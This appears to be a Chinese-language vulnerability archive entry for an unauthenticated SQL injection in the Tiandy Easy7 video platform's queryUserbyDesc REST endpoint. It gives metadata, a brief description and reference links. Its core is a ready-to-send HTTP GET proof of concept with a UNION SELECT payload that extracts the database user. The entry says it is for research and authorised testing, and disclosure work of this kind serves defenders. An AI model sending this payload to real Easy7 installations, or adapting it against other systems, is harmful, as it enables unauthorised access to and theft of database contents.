---
title: 天地伟业Easy7 queryUserbyDesc 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-12-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10409.html
biupoc_url: https://poc.biu.life/ti/Qvr3tUrM7bnOXa8NCy_zmb4-azMEPKbiV6ZJ-Zc5kw9Z23OlvnFwxKZ-CDpEONVwC5tP3-W5OeF2Dfpj22amljH79mO0KCzAgtUeVSgLvjEUdg
references:
- https://mrxn.net/jswz/easy7-user-queryUserbyDesc-sqli.html
- https://www.gm7.org/archives/13769
- https://ddpoc.com/DVB-2025-10409.html
- https://security.zone.ci/secarticles/wx/502366.html
- https://www.gm7.org/archives/46904
- https://cn-sec.com/archives/5227768.html
- https://mrxn.net/jswz/easy7-rest-inquestRoom-isHashCameraAuth-sqli.html
---

# 天地伟业Easy7 queryUserbyDesc 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Qvr3tUrM7bnOXa8NCy_zmb4-azMEPKbiV6ZJ-Zc5kw9Z23OlvnFwxKZ-CDpEONVwC5tP3-W5OeF2Dfpj22amljH79mO0KCzAgtUeVSgLvjEUdg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-12-03
- **PoC 状态**：Public

## 描述

天地伟业Easy7平台存在前台SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
GET /Easy7/rest/user/queryUserbyDesc?userDesc=1'+UNION+ALL+SELECT+CONCAT(0x7e,USER(),0x7e),41,41--+- HTTP/1.1
```

独立文件：[`pocs/2025/2025_天地伟业easy7-queryuserbydesc-存在sql注入漏洞.http`](../../pocs/2025/2025_天地伟业easy7-queryuserbydesc-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10409.html
- https://mrxn.net/jswz/easy7-user-queryUserbyDesc-sqli.html
- https://www.gm7.org/archives/13769
- https://ddpoc.com/DVB-2025-10409.html
- https://security.zone.ci/secarticles/wx/502366.html
- https://www.gm7.org/archives/46904
- https://cn-sec.com/archives/5227768.html
- https://mrxn.net/jswz/easy7-rest-inquestRoom-isHashCameraAuth-sqli.html
